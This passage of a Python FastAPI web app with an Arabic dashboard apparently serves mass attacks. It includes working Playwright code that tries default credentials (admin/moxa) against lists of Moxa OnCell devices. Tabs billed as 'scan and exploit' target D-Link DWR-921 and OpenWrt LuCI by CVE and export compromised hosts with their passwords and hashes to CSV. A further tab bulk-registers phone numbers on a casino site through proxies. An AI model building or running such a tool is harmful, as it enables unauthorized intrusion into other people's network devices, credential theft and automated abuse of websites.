<button class="tab-btn" onclick="switchTab('tab-moxa',this)">🔐 أجهزة Moxa</button>
<button class="tab-btn dlink" onclick="switchTab('tab-dlink',this)">📡 فحص D-Link</button>
<button class="tab-btn luci" onclick="switchTab('tab-luci',this)">🌐 فحص LuCI</button>
<button class="tab-btn" onclick="switchTab('tab-inspector',this)">🕵️ المفتش</button>
</div>

<!-- CASINO -->
<div id="tab-casino" class="card active"><h2>⚙️ إعدادات التسجيل</h2>
<form id="form"><label>ملف الأرقام (txt):</label><input type="file" id="phones_file" accept=".txt" required>
<div class="grid-3"><div><label>مقدمة الدولة:</label><input type="text" id="country_code" value="+970" required></div><div><label>الدورات:</label><input type="number" id="cycles" value="1" min="1" required></div><div><label>فاصل (ث):</label><input type="number" id="delay" value="5" min="1" required></div></div>
<label>رابط الموقع:</label><input type="text" id="base_url" placeholder="https://real-site.com" required>
<label>البروكسي (اختياري):</label><input type="text" id="proxy_url" placeholder="http://user:pass@ip:port">
<button type="submit" id="startBtn" class="btn btn-blue">🚀 بدء التسجيل</button></form>
<div class="status-box" id="status"></div>
<div id="resultsContainer" style="display:none"><div class="progress-wrap"><div class="progress-bar" id="progressBar"></div></div><p id="progressText" style="font-size:13px;color:var(--muted)"></p>
<div class="table-container"><table id="resultsTable"><thead><tr><th>#</th><th>الرقم</th><th>الحالة</th><th>السبب</th></tr></thead><tbody></tbody></table></div></div></div>

<!-- MOXA (مبسط) -->
<div id="tab-moxa" class="card"><h2>🔐 أجهزة Moxa OnCell</h2>
<form id="moxaForm"><label>ملف الأهداف:</label><input type="file" id="moxa_file" accept=".txt" required>
<div class="grid-2"><div><label>المستخدم:</label><input type="text" id="moxa_user" value="admin" required></div><div><label>كلمة المرور:</label><input type="password" id="moxa_pass" value="moxa" required></div></div>
<button type="submit" id="moxaBtn" class="btn btn-purple">🔓 دخول</button></form>
<div class="status-box" id="moxaStatus"></div>
<div id="moxaResultsContainer" style="display:none"><div class="progress-wrap"><div class="progress-bar purple" id="moxaProgressBar"></div></div><p id="moxaProgressText"></p>
<div class="table-container"><table id="moxaResultsTable"><thead><tr><th>#</th><th>الهدف</th><th>الحالة</th><th>الملاحظة</th></tr></thead><tbody></tbody></table></div></div></div>

<!-- D-LINK -->
<div id="tab-dlink" class="card"><h2>📡 فحص واستغلال D-Link DWR-921</h2>
<form id="dlinkForm">
<label>ملف الأهداف (IP أو IP:Port - سطر لكل هدف):</label>
<input type="file" id="dlink_file" accept=".txt" required>
<div class="grid-2">
<div><label>Timeout (ث):</label><input type="number" id="dlink_timeout" value="8" min="3" max="30" required></div>
<div style="display:flex;align-items:flex-end;padding-bottom:16px;color:var(--muted);font-size:13px;">المحرك يفحص: CVE-2018-10822 / 10823 / 10824 / 19300 / CVE-2026-2168</div>
</div>
<button type="submit" id="dlinkBtn" class="btn btn-red">🚀 بدء الفحص والاستغلال</button>
</form>
<div class="status-box" id="dlinkStatus"></div>
<div id="dlinkResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar red" id="dlinkProgressBar"></div></div>
<p id="dlinkProgressText" style="font-size:13px;color:var(--muted)"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px;">
<span class="badge badge-success" id="dlinkSuccessBadge">✅ مصاب: 0</span>
<span class="badge badge-fail" id="dlinkFailBadge">❌ سليم/غير معروف: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:var(--muted)" id="dlinkTotalBadge">📊 الإجمالي: 0</span>
</div>
<a id="dlinkDownloadLink" class="download-link" href="#">📥 تحميل النتائج (CSV)</a>
<div class="table-container"><table id="dlinkResultsTable">
<thead><tr><th>#</th><th>الهدف</th><th>الموديل</th><th>الفيرموير</th><th>كلمة المرور</th><th>الثغرة</th><th>الحالة</th></tr></thead>
<tbody></tbody></table></div></div>
<div id="dlinkHistory" style="display:none;margin-top:20px;">
<h3 style="color:var(--muted);font-size:13px;margin-bottom:8px;">📜 سجل العمليات</h3>
<div class="table-container" style="max-height:220px;"><table id="dlinkHistoryTable">
<thead><tr><th>التاريخ</th><th>الحالة</th><th>المصابون</th><th>التقدم</th><th>عرض</th></tr></thead><tbody></tbody></table></div></div></div>


<!-- LUCI -->
<div id="tab-luci" class="card"><h2>🌐 فحص واستغلال OpenWrt LuCI</h2>
<form id="luciForm">
<label>ملف الأهداف (IP أو IP:Port - سطر لكل هدف):</label>
<input type="file" id="luci_file" accept=".txt" required>
<div class="grid-2">
<div><label>Timeout (ث):</label><input type="number" id="luci_timeout" value="8" min="3" max="30" required></div>
<div style="display:flex;align-items:flex-end;padding-bottom:16px;color:var(--muted);font-size:13px;">المحرك: CVE-2025-67038 (بدون مصادقة) + بيانات دخول افتراضية + JSON-RPC</div>
</div>
<button type="submit" id="luciBtn" class="btn btn-purple">🚀 بدء الفحص</button>
</form>
<div class="status-box" id="luciStatus"></div>
<div id="luciResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar purple" id="luciProgressBar"></div></div>
<p id="luciProgressText" style="font-size:13px;color:var(--muted)"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px;">
<span class="badge badge-success" id="luciSuccessBadge">✅ مصاب: 0</span>
<span class="badge badge-fail" id="luciFailBadge">❌ سليم: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:var(--muted)" id="luciTotalBadge">📊 الإجمالي: 0</span>
</div>
<a id="luciDownloadLink" class="download-link" href="#">📥 تحميل النتائج (CSV)</a>
<div class="table-container"><table id="luciResultsTable">
<thead><tr><th>#</th><th>الهدف</th><th>الموديل</th><th>الفيرموير</th><th>المستخدم</th><th>كلمة المرور</th><th>Hash</th><th>الثغرة</th><th>الحالة</th></tr></thead>
<tbody></tbody></table></div></div>
<div id="luciHistory" style="display:none;margin-top:20px;">
<h3 style="color:var(--muted);font-size:13px;margin-bottom:8px;">📜 سجل العمليات</h3>
<div class="table-container" style="max-height:220px;"><table id="luciHistoryTable">
<thead><tr><th>التاريخ</th><th>الحالة</th><th>المصابون</th><th>التقدم</th><th>عرض</th></tr></thead><tbody></tbody></table></div></div></div>

<!-- INSPECTOR -->
<div id="tab-inspector" class="card"><h2>🕵️ مفتش الصفحات</h2>
<form action="/inspect" method="get" target="_blank"><label>رابط الفحص:</label><input type="text" name="url" placeholder="example.com" required><button type="submit" class="btn btn-green">🔍 فحص</button></form></div>
</div>

<script>
function switchTab(id,btn){document.querySelectorAll('.tab-btn').forEach(b=>b.classList.remove('active'));document.querySelectorAll('.card').forEach(c=>c.classList.remove('active'));btn.classList.add('active');document.getElementById(id).classList.add('active');}

// ===== CASINO =====
const form=document.getElementById('form'),statusEl=document.getElementById('status'),resultsContainer=document.getElementById('resultsContainer');
let currentJob=null,pollTimer=null;
form.addEventListener('submit',async e=>{e.preventDefault();const btn=document.getElementById('startBtn');btn.disabled=true;statusEl.style.display='block';statusEl.textContent='📤 جاري الرفع...';const fd=new FormData();fd.append('file',document.getElementById('phones_file').files[0]);fd.append('country_code',document.getElementById('country_code').value);fd.append('cycles',document.getElementById('cycles').value);fd.append('delay',document.getElementById('delay').value);fd.append('base_url',document.getElementById('base_url').value);fd.append('proxy_url',document.getElementById('proxy_url').value);try{const r=await fetch('/start',{method:'POST',body:fd});const d=await r.json();if(!r.ok)throw new Error(d.detail||'خطأ');currentJob=d.job_id;statusEl.textContent='✅ بدأت ('+d.total+' محاولة)';resultsContainer.style.display='block';pollTimer=setInterval(fetchStatus,2000);}catch(err){statusEl.textContent='❌ '+err.message;btn.disabled=false;}});
async function fetchStatus(){if(!currentJob)return;try{const r=await fetch('/status/'+currentJob);const d=await r.json();const pct=d.total?Math.round(d.done/d.total*100):0;document.getElementById('progressBar').style.width=pct+'%';document.getElementById('progressText').textContent=d.done+' / '+d.total+' ('+pct+'%) — '+d.status;const tb=document.querySelector('#resultsTable tbody');tb.innerHTML='';d.results.slice().reverse().forEach((x,i)=>{let b=x.status==='success'?'<span class="badge badge-success">نجح</span>':'<span class="badge badge-fail">فشل</span>';tb.innerHTML+='<tr><td>'+(d.results.length-i)+'</td><td dir="ltr">'+x.phone+'</td><td>'+b+'</td><td>'+(x.reason||'')+'</td></tr>';});if(['completed','error','stopped'].includes(d.status)){clearInterval(pollTimer);document.getElementById('startBtn').disabled=false;}}catch(e){console.error(e);}}

// ===== MOXA =====
const moxaForm=document.getElementById('moxaForm'),moxaStatus=document.getElementById('moxaStatus'),moxaResultsContainer=document.getElementById('moxaResultsContainer');
let currentMoxaJob=null,moxaPollTimer=null;
moxaForm.addEventListener('submit',async e=>{e.preventDefault();const btn=document.getElementById('moxaBtn');btn.disabled=true;moxaStatus.style.display='block';moxaStatus.textContent='📤 جاري الرفع...';const fd=new FormData();fd.append('file',document.getElementById('moxa_file').files[0]);fd.append('user',document.getElementById('moxa_user').value);fd.append('password',document.getElementById('moxa_pass').value);try{const r=await fetch('/start-moxa',{method:'POST',body:fd});const d=await r.json();if(!r.ok)throw new Error(d.detail||'خطأ');currentMoxaJob=d.job_id;localStorage.setItem('moxaJob',d.job_id);moxaStatus.textContent='✅ بدأ ('+d.total+' هدف)';moxaResultsContainer.style.display='block';moxaPollTimer=setInterval(fetchMoxaStatus,2000);}catch(err){moxaStatus.textContent='❌ '+err.message;btn.disabled=false;}});
async function fetchMoxaStatus(){if(!currentMoxaJob)return;try{const r=await fetch('/status-moxa/'+currentMoxaJob);const d=await r.json();if(d.detail){clearInterval(moxaPollTimer);return;}const pct=d.total?Math.round(d.done/d.total*100):0;document.getElementById('moxaProgressBar').style.width=pct+'%';document.getElementById('moxaProgressText').textContent=d.done+' / '+d.total+' ('+pct+'%) — '+d.status;const tb=document.querySelector('#moxaResultsTable tbody');tb.innerHTML='';d.results.slice().reverse().forEach((x,i)=>{let b=x.status==='success'?'<span class="badge badge-success">نجح</span>':'<span class="badge badge-fail">فشل</span>';tb.innerHTML+='<tr><td>'+(d.results.length-i)+'</td><td dir="ltr">'+x.target+'</td><td>'+b+'</td><td dir="ltr" style="font-size:11px">'+(x.reason||'')+'</td></tr>';});if(['completed','error','stopped'].includes(d.status)){clearInterval(moxaPollTimer);document.getElementById('moxaBtn').disabled=false;}}catch(e){console.error(e);}}

// ===== D-LINK =====
const dlinkForm=document.getElementById('dlinkForm'),dlinkStatus=document.getElementById('dlinkStatus'),dlinkResultsContainer=document.getElementById('dlinkResultsContainer');
let currentDlinkJob=null,dlinkPollTimer=null;
dlinkForm.addEventListener('submit',async e=>{e.preventDefault();const btn=document.getElementById('dlinkBtn');btn.disabled=true;dlinkStatus.style.display='block';dlinkStatus.textContent='📤 جاري رفع الملف...';const fd=new FormData();fd.append('file',document.getElementById('dlink_file').files[0]);fd.append('timeout',document.getElementById('dlink_timeout').value);try{const r=await fetch('/start-dlink',{method:'POST',body:fd});const d=await r.json();if(!r.ok)throw new Error(d.detail||'خطأ');currentDlinkJob=d.job_id;localStorage.setItem('dlinkJob',d.job_id);dlinkStatus.textContent='✅ بدأ الفحص ('+d.total+' هدف)';dlinkResultsContainer.style.display='block';dlinkPollTimer=setInterval(fetchDlinkStatus,2000);}catch(err){dlinkStatus.textContent='❌ '+err.message;btn.disabled=false;}});
async function fetchDlinkStatus(){if(!currentDlinkJob)return;try{const r=await fetch('/status-dlink/'+currentDlinkJob);const d=await r.json();if(d.detail){clearInterval(dlinkPollTimer);return;}const pct=d.total?Math.round(d.done/d.total*100):0;document.getElementById('dlinkProgressBar').style.width=pct+'%';document.getElementById('dlinkProgressText').textContent=d.done+' / '+d.total+' ('+pct+'%) — '+d.status;const tb=document.querySelector('#dlinkResultsTable tbody');tb.innerHTML='';let sc=0;d.results.slice().reverse().forEach((x,i)=>{if(x.vulnerable)sc++;let b=x.vulnerable?'<span class="badge badge-success">مصاب</span>':'<span class="badge badge-fail">سليم</span>';tb.innerHTML+='<tr><td>'+(d.results.length-i)+'</td><td dir="ltr">'+x.target+'</td><td dir="ltr">'+(x.model||'-')+'</td><td dir="ltr">'+(x.firmware||'-')+'</td><td dir="ltr" style="color:#34d399;font-weight:700">'+(x.password||'-')+'</td><td dir="ltr" style="font-size:11px">'+(x.source||'-')+'</td><td>'+b+'</td></tr>';});document.getElementById('dlinkSuccessBadge').textContent='✅ مصاب: '+sc;document.getElementById('dlinkFailBadge').textContent='❌ سليم: '+((d.done||0)-sc);document.getElementById('dlinkTotalBadge').textContent='📊 الإجمالي: '+(d.total||0);if(sc>0){const dl=document.getElementById('dlinkDownloadLink');dl.style.display='block';dl.href='/download-dlink/'+currentDlinkJob;}if(['completed','error','stopped'].includes(d.status)){clearInterval(dlinkPollTimer);dlinkPollTimer=null;document.getElementById('dlinkBtn').disabled=false;loadDlinkHistory();}}catch(e){console.error(e);}}

async function loadDlinkHistory(){try{const r=await fetch('/dlink-jobs');const d=await r.json();const el=document.getElementById('dlinkHistory');const tb=document.querySelector('#dlinkHistoryTable tbody');if(!d.jobs||!d.jobs.length){el.style.display='none';return;}el.style.display='block';tb.innerHTML='';d.jobs.slice(0,15).forEach(j=>{const dt=new Date(j.created_at||Date.now()).toLocaleString('ar-EG');const btn='<button data-jobid="'+j.job_id+'" data-jobtype="dlink" style="padding:4px 12px;font-size:11px;background:rgba(239,68,68,.2);border:1px solid #ef4444;color:#f87171;border-radius:6px;cursor:pointer;">عرض</button>';tb.innerHTML+='<tr><td style="font-size:11px">'+dt+'</td><td>'+j.status+'</td><td>'+j.success_count+'/'+j.total+'</td><td>'+j.done+'/'+j.total+'</td><td>'+btn+'</td></tr>';});}catch(e){console.error(e);}}
function viewDlinkJob(id){currentDlinkJob=id;localStorage.setItem('dlinkJob',id);document.getElementById('dlinkResultsContainer').style.display='block';fetchDlinkStatus();if(!dlinkPollTimer)dlinkPollTimer=setInterval(fetchDlinkStatus,2000);}

document.addEventListener('DOMContentLoaded',()=>{loadDlinkHistory();const s=localStorage.getItem('dlinkJob');if(s){currentDlinkJob=s;document.getElementById('dlinkResultsContainer').style.display='block';fetchDlinkStatus();dlinkPollTimer=setInterval(fetchDlinkStatus,2000);}setInterval(loadDlinkHistory,30000);});

// ===== LUCI =====
const luciForm=document.getElementById('luciForm'),luciStatus=document.getElementById('luciStatus'),luciResultsContainer=document.getElementById('luciResultsContainer');
let currentLuciJob=null,luciPollTimer=null;
luciForm.addEventListener('submit',async e=>{e.preventDefault();const btn=document.getElementById('luciBtn');btn.disabled=true;luciStatus.style.display='block';luciStatus.textContent='📤 جاري الرفع...';const fd=new FormData();fd.append('file',document.getElementById('luci_file').files[0]);fd.append('timeout',document.getElementById('luci_timeout').value);try{const r=await fetch('/start-luci',{method:'POST',body:fd});const d=await r.json();if(!r.ok)throw new Error(d.detail||'خطأ');currentLuciJob=d.job_id;localStorage.setItem('luciJob',d.job_id);luciStatus.textContent='✅ بدأ الفحص ('+d.total+' هدف)';luciResultsContainer.style.display='block';luciPollTimer=setInterval(fetchLuciStatus,2000);}catch(err){luciStatus.textContent='❌ '+err.message;btn.disabled=false;}});
async function fetchLuciStatus(){if(!currentLuciJob)return;try{const r=await fetch('/status-luci/'+currentLuciJob);const d=await r.json();if(d.detail){clearInterval(luciPollTimer);return;}const pct=d.total?Math.round(d.done/d.total*100):0;document.getElementById('luciProgressBar').style.width=pct+'%';document.getElementById('luciProgressText').textContent=d.done+' / '+d.total+' ('+pct+'%) — '+d.status;const tb=document.querySelector('#luciResultsTable tbody');tb.innerHTML='';let sc=0;d.results.slice().reverse().forEach((x,i)=>{if(x.vulnerable)sc++;let b=x.vulnerable?'<span class="badge badge-success">مصاب</span>':'<span class="badge badge-fail">سليم</span>';var pwdCell = x.password ? '<span style="color:#34d399;font-weight:700">'+x.password+'</span>' : (x.hash ? '<span style="color:#f59e0b;font-size:10px">[hash]</span>' : '-');
tb.innerHTML+='<tr><td>'+(d.results.length-i)+'</td><td dir="ltr">'+x.target+'</td><td dir="ltr">'+(x.model||'-')+'</td><td dir="ltr">'+(x.firmware||'-')+'</td><td dir="ltr">'+(x.username||'-')+'</td><td dir="ltr">'+pwdCell+'</td><td dir="ltr" style="font-size:9px;color:#a78bfa;max-width:120px;overflow:hidden;text-overflow:ellipsis">'+(x.hash||'-')+'</td><td dir="ltr" style="font-size:10px">'+(x.source||'-')+'</td><td>'+b+'</td></tr>';});document.getElementById('luciSuccessBadge').textContent='✅ مصاب: '+sc;document.getElementById('luciFailBadge').textContent='❌ سليم: '+((d.done||0)-sc);document.getElementById('luciTotalBadge').textContent='📊 الإجمالي: '+(d.total||0);if(sc>0){const dl=document.getElementById('luciDownloadLink');dl.style.display='block';dl.href='/download-luci/'+currentLuciJob;}if(['completed','error','stopped'].includes(d.status)){clearInterval(luciPollTimer);luciPollTimer=null;document.getElementById('luciBtn').disabled=false;loadLuciHistory();}}catch(e){console.error(e);}}
async function loadLuciHistory(){try{const r=await fetch('/luci-jobs');const d=await r.json();const el=document.getElementById('luciHistory');const tb=document.querySelector('#luciHistoryTable tbody');if(!d.jobs||!d.jobs.length){el.style.display='none';return;}el.style.display='block';tb.innerHTML='';d.jobs.slice(0,15).forEach(j=>{const dt=new Date(j.created_at||Date.now()).toLocaleString('ar-EG');const btn='<button data-jobid="'+j.job_id+'" data-jobtype="luci" style="padding:4px 12px;font-size:11px;background:rgba(139,92,246,.2);border:1px solid #8b5cf6;color:#a78bfa;border-radius:6px;cursor:pointer;">عرض</button>';tb.innerHTML+='<tr><td style="font-size:11px">'+dt+'</td><td>'+j.status+'</td><td>'+j.success_count+'/'+j.total+'</td><td>'+j.done+'/'+j.total+'</td><td>'+btn+'</td></tr>';});}catch(e){console.error(e);}}
function viewLuciJob(id){currentLuciJob=id;localStorage.setItem('luciJob',id);document.getElementById('luciResultsContainer').style.display='block';fetchLuciStatus();if(!luciPollTimer)luciPollTimer=setInterval(fetchLuciStatus,2000);}
document.addEventListener('DOMContentLoaded',()=>{loadLuciHistory();const s=localStorage.getItem('luciJob');if(s){currentLuciJob=s;document.getElementById('luciResultsContainer').style.display='block';fetchLuciStatus();luciPollTimer=setInterval(fetchLuciStatus,2000);}setInterval(loadLuciHistory,30000);});


// Event delegation (يحل مشكلة escaping onclick)
document.addEventListener('click', function(e) {
  var el = e.target.closest('button[data-jobid]');
  if(!el) return;
  var jid = el.getAttribute('data-jobid');
  var jtype = el.getAttribute('data-jobtype');
  if(jtype === 'dlink' && typeof viewDlinkJob === 'function') viewDlinkJob(jid);
  else if(jtype === 'luci' && typeof viewLuciJob === 'function') viewLuciJob(jid);
});
</script></body></html>"""

@app.get("/", response_class=HTMLResponse)
async def index(): return INDEX_HTML

@app.get("/health")
async def health(): return {"status":"ok"}



# ========== LUCI ROUTES ==========
LUCI_JOBS = _load(os.path.join(BASE_TMP, "luci_jobs.json"))
def _save_luci(): _save(os.path.join(BASE_TMP, "luci_jobs.json"), LUCI_JOBS)

@app.post("/start-luci")
async def start_luci(file: UploadFile = File(...), timeout: int = Form(8)):
    raw = await file.read()
    lines = [ln.strip() for ln in raw.decode("utf-8", "ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    targets = []
    for ln in lines:
        if ":" in ln:
            h, p = ln.rsplit(":", 1)
            try: targets.append((h.strip(), int(p)))
            except ValueError: targets.append((ln, None))
        else:
            targets.append((ln, None))
    if not targets: raise HTTPException(400, "الملف فارغ")
    jid = str(uuid.uuid4())[:8]
    LUCI_JOBS[jid] = {"status":"running","total":len(targets),"done":0,"results":[],"success_count":0,
                      "created_at":datetime.utcnow().isoformat()}
    _save_luci()
    asyncio.create_task(run_luci_job(jid, targets, timeout))
    return {"job_id": jid, "total": len(targets)}

@app.get("/status-luci/{jid}")
async def status_luci(jid: str):
    if jid not in LUCI_JOBS: raise HTTPException(404)
    return LUCI_JOBS[jid]

@app.get("/luci-jobs")
async def luci_jobs():
    items = [{"job_id":k,"status":v.get("status",""),"total":v.get("total",0),
              "done":v.get("done",0),"success_count":v.get("success_count",0),
              "created_at":v.get("created_at","")} for k,v in LUCI_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

@app.get("/download-luci/{jid}")
async def download_luci(jid: str):
    job = LUCI_JOBS.get(jid)
    if not job: raise HTTPException(404)
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["Target","Model","Firmware","Username","Password","Source","Reason"])
    n = 0
    for r in job["results"]:
        if r.get("vulnerable"):
            w.writerow([r.get("target",""),r.get("model",""),r.get("firmware",""),r.get("username",""),
                        r.get("password",""),r.get("source",""),r.get("reason","")]); n += 1
    if n == 0: raise HTTPException(400, "لا توجد نتائج ناجحة")
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
                             headers={"Content-Disposition": f'attachment; filename="luci_success_{jid}.csv"'})

async def run_luci_job(jid, targets, timeout):
    job = LUCI_JOBS[jid]
    sem = asyncio.Semaphore(8)
    async def one(item):
        async with sem:
            host, port = item
            res = await asyncio.to_thread(_luci_scan, host, port, timeout)
            job["results"].append(res)
            job["done"] += 1
            if res.get("vulnerable"): job["success_count"] = job.get("success_count",0) + 1
            _save_luci()
    try:
        await asyncio.gather(*[one(t) for t in targets])
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_luci()

# ===== MOXA (مبسط، أبقِ نسختك الكاملة إن أردت) =====
MOXA_JOBS = _load(os.path.join(BASE_TMP,"moxa_jobs.json"))
def _save_moxa(): _save(os.path.join(BASE_TMP,"moxa_jobs.json"), MOXA_JOBS)

@app.post("/start-moxa")
async def start_moxa(file: UploadFile = File(...), user: str = Form(...), password: str = Form(...)):
    raw = await file.read()
    targets = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not targets: raise HTTPException(400,"الملف فارغ")
    jid = str(uuid.uuid4())[:8]
    MOXA_JOBS[jid] = {"status":"running","total":len(targets),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat()}
    _save_moxa()
    asyncio.create_task(run_moxa_job(jid, targets, user, password))
    return {"job_id":jid,"total":len(targets)}

@app.get("/status-moxa/{jid}")
async def status_moxa(jid: str):
    if jid not in MOXA_JOBS: raise HTTPException(404)
    return MOXA_JOBS[jid]

async def run_moxa_job(jid, targets, user, pw):
    job = MOXA_JOBS[jid]
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            for t in targets:
                res = {"target":t,"status":"failed","reason":""}
                try:
                    ctx = await browser.new_context(ignore_https_errors=True)
                    page = await ctx.new_page()
                    base = t if t.startswith("http") else f"http://{t}"
                    await page.goto(f"{base}/Login.asp", wait_until="networkidle", timeout=15000)
                    await page.fill('input[name="Username"]', user)
                    await page.fill('input[name="Password"]', pw)
                    await page.click('input[name="Submit"]')
                    await page.wait_for_load_state("networkidle", timeout=15000)
                    await page.goto(f"{base}/home.asp", wait_until="networkidle", timeout=15000)
                    if "toplogo" in (await page.content()) and "InputPassword" not in (await page.content()):
                        res["status"]="success"; res["reason"]="Login Successful"
                    else: res["reason"]="Wrong credentials"
                    await ctx.close()
                except Exception as e: res["reason"]=str(e)[:100]
                job["results"].append(res); job["done"]+=1
                job["success_count"]=sum(1 for r in job["results"] if r["status"]=="success")
                _save_moxa()
            await browser.close()
        job["status"]="completed"
    except Exception as e:
        job["status"]="error"; job["error"]=str(e)[:200]
    _save_moxa()

# ===== INSPECT =====
@app.get("/inspect", response_class=HTMLResponse)
async def inspect(url: str = ""):
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            ctx = await browser.new_context(ignore_https_errors=True)
            page = await ctx.new_page()
            await page.goto(url if url.startswith("http") else "https://"+url, wait_until="domcontentloaded", timeout=30000)
            title = await page.title()
            shot = base64.b64encode(await page.screenshot()).decode()
            await browser.close()
            return f"<html dir='rtl'><body style='background:#0f172a;color:#e2e8f0;padding:20px'><h1>Title: {title}</h1><img src='data:image/png;base64,{shot}' style='max-width:100%'/></body></html>"
    except Exception as e:
        return f"<html><body style='color:red'>Error: {e}</body></html>"

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.getenv("PORT","8000")))
